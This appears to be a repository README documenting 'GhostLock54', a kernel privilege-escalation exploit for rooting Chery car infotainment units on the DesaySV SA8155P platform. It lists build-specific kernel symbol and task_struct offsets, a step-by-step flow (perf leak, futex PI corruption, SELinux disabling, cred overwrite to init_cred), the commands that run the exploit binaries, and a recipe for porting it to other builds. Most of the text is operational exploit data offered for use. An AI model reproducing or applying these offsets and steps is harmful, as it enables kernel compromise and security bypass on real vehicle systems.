# GhostLock54 offsets / implementation notes

This document extracts the **temporary-root** offsets and binary/tool mapping
for the three community cases archived in this repository.

> These offsets are **kernel-build specific**. A wrong offset can panic or
> corrupt the kernel. Always run `--leak-only` before `--root-check`.
> Authorized devices only.

## Common geometry

All three devices are DesaySV `g7ph_t18p` / SA8155P / Android 11 /
`5.4.86-qgki`.

```text
_text / LINK_TEXT       0xffffffc010080000
H low 14 bits           0x3E70
waiter                  H - 0x198
FPSIMD local base       H - 0x2E0
stamp vregs offset      0x148
fake_lock               H - 0x2D8
fake_lock vregs offset  0x08
fake_lock span          0x58

task_struct:
  cred                  0x740
  real_cred             0x738
  seccomp               0x7E8
  pi_lock               0x80C
  pi_waiters            0x818
  pi_waiters_leftmost   0x820
  pi_blocked_on         0x830
```

The kernel symbol offsets below are all `symbol_address - 0xffffffc010080000`.

## 1. Arrizo 8 (艾瑞泽8)

```text
device/build   DesaySV g7ph_t18p
kernel         5.4.86-qgki
build          eng.ici2.20260703.163848
               ici2@94c10890eb67
system         G7PH_CHERY_CHN_HS_OTA3_03_29575_260709_R
binary         ghostlock54-g7ph_t18p
size/hash      48,240 / 044cc41366955055242de22b40eb8e4eeabd834c19e357f6a0a46e80a9dec73c
source         arrizo8/src/
header         arrizo8/kernel_offsets_ici2_20260703.h
```

| symbol | offset |
|---|---|
| `init_task` | `0x02241540` |
| `init_cred` | `0x0224CC00` |
| `selinux_state` | `0x0240A118` |
| `__log_buf` | `0x023B09AC` |
| `task_state` | `0x004CAA00` |
| `futex_wait_requeue_pi` | `0x002BFF3C` |
| `kallsyms_lookup_name` | `0x002CF114` |
| `sel_read_enforce` | `0x00690728` |

Status: temporary and permanent root verified on the matching unit; permanent
root via Magisk-patched `boot_b`.

## 2. Yaoguang (瑶光)

```text
device/build   DesaySV g7ph_t18p
kernel         5.4.86-qgki
build          eng.ici2.20251225.204304
               ici2@e3fb757690f8
binary         ghostlock54-daemonize-g7ph_t18p
size/hash      48,080 / 9341ba3e9398de38c2c0ac735c4b157acfd4c54ffeca804db85152116370ce03
header         yaoguang/kernel_offsets_ici2_20251225.h
```

| symbol | offset |
|---|---|
| `init_task` | `0x022212C0` |
| `init_cred` | `0x0222CC00` |
| `selinux_state` | `0x023EA258` |
| `__log_buf` | `0x02390AEC` |
| `task_state` | `0x004CB5A8` |
| `futex_wait_requeue_pi` | `0x002C0AE4` |
| `kallsyms_lookup_name` | `0x002CFCBC` |
| `sel_read_enforce` | `0x006912D0` |

The kit's own README reports permanent root completed on the matching unit.
The v2.0.1 GUI report separately says the GUI itself was only dry-run tested;
the offset/binary evidence comes from the kit.

## 3. Ruihu9 (瑞虎9) — three builds

The `gl54` binaries are 48,080 bytes. Offsets were recovered from each
`boot_patched_*.img` kernel by `vmlinux-to-elf` and cross-checked against the
binary's `selinux_state` calculation.

### 3.1 01.06

```text
build   eng.ici2.20241107.210911
binary  ruihu9/gl54-06z
hash    A01C927764875675B31A65AFF7D38F8DF808D156B771614F9B1F46749B72B6C8
header  ruihu9/kernel_offsets_ici2_20241107.h
```

| symbol | offset |
|---|---|
| `init_task` | `0x02241480` |
| `init_cred` | `0x0224CC00` |
| `selinux_state` | `0x024090D8` |
| `__log_buf` | `0x023AF96C` |
| `task_state` | `0x004CB800` |
| `futex_wait_requeue_pi` | `0x002C0D3C` |
| `kallsyms_lookup_name` | `0x002CFF14` |
| `sel_read_enforce` | `0x00691528` |

Status: same mechanism, **not real-car verified**.

### 3.2 01.07

```text
build   eng.ici2.20250417.180816
binary  ruihu9/gl54-07z
hash    5C1017D2C02D5CD7A15F5F9F8F8449F65523F48E12EEDAF80FA8C732985E4EFC
header  ruihu9/kernel_offsets_ici2_20250417.h
```

| symbol | offset |
|---|---|
| `init_task` | `0x022312C0` |
| `init_cred` | `0x0223CC00` |
| `selinux_state` | `0x023FA258` |
| `__log_buf` | `0x023A0AEC` |
| `task_state` | `0x004CB5B4` |
| `futex_wait_requeue_pi` | `0x002C0AF0` |
| `kallsyms_lookup_name` | `0x002CFCC8` |
| `sel_read_enforce` | `0x006912DC` |

Status: **real-car verified** (01.07, temporary + permanent root).

### 3.3 01.08

```text
build   eng.ici2.20260115.231200
binary  ruihu9/gl54-08
hash    CEE1F76EED67B434A961C13D71233992696E86240E6CCABFA4B3D86AE1D5284B
header  ruihu9/kernel_offsets_ici2_20260115.h
```

| symbol | offset |
|---|---|
| `init_task` | `0x02211540` |
| `init_cred` | `0x0221CC00` |
| `selinux_state` | `0x023D7118` |
| `__log_buf` | `0x0237D9AC` |
| `task_state` | `0x004CB9CC` |
| `futex_wait_requeue_pi` | `0x002C0F08` |
| `kallsyms_lookup_name` | `0x002D00E0` |
| `sel_read_enforce` | `0x006916F4` |

Status: same mechanism, **not real-car verified**.

## Implementation

All three use the same GhostLock54 flow:

1. `prepare_perf()` + `perf_event_open` sampling of `sel_read_enforce`;
2. leak `selinux_state`, compute `_text = selinux_state - OFF_SELINUX_STATE`;
3. sample `task_state()` for the current `task_struct`;
4. sample `futex_wait_requeue_pi` for the syscall stack `H`; require
   `H & 0x3fff == 0x3e70`;
5. derive waiter/fake_lock/FPSIMD positions from `H`;
6. PI deadlock + `SIGUSR2` FPSIMD stamp + `sched_setscheduler` `rb_erase`;
7. first write: `selinux_state` enforcing 1 → 0;
8. `task->cred` / `real_cred` → `init_cred`;
9. repair `init_cred+4` (uid/gid);
10. start `ghostlockd` / `--su`.

`gl54`/`gl54-activate.sh` uses the two-phase form:

```sh
gl54 --leak-only            # read-only verification
gl54                        # first write: SELinux 1 -> 0
gl54 --root --no-enforce    # cred -> init_cred, ghostlockd
```

Arrizo8's `一键root.sh` wraps the same flow and then Magisk-patches `boot_b`.
Yaoguang and Ruihu9 have their own GUI/PS wrappers; the temporary-root core is
the same.

## Recomputing offsets for another build

```sh
# 1. boot.img (or payload.bin -> boot.img) -> kernel Image
# 2. recover symbols
vmlinux-to-elf kernel_Image vmlinux.elf

# 3. read the eight symbols
llvm-nm -n vmlinux.elf | grep -E \
  ' (init_task|init_cred|selinux_state|__log_buf|task_state|futex_wait_requeue_pi|kallsyms_lookup_name|sel_read_enforce)$'

# 4. offset = addr - 0xffffffc010080000
```

Then replace the build-specific header and rebuild with NDK r27c. Run
`--leak-only` first; only then `--root-check`/`gl54` first write.

## Tool packages

Full packages are archived as release assets (third-party, not MIT):

- Arrizo8: `Arrizo8-2.12.01-system-root.zip` — `success-cases-v1.0`
- Yaoguang: `Yaoguang-Root-GUI-v2.0.1.zip` — `success-cases-v1.0`
- Ruihu9: **not uploaded as a full package** (it contains boot/Magisk/MT
  binaries). Only its offsets, `gl54` binaries and `gl54-activate.sh` are in
  this offset pack.

## Notes / risks

- Offsets are only valid for the exact build listed.
- Do not mix a binary/header from one build with another kernel.
- Ruihu9 01.06/01.08 are not real-car verified.
- Yaoguang v2.0.1 GUI is not real-car verified, although the kit claims a
  completed permanent root.
- Arrizo8 includes a 64 MiB original boot backup in its zip; Ruihu9's full zip
  lacks the documented `原厂boot备份` file (and is not uploaded).
- These are third-party research artifacts; see the repository's
  `SUCCESS-CASES.md` and `SECURITY.md`.



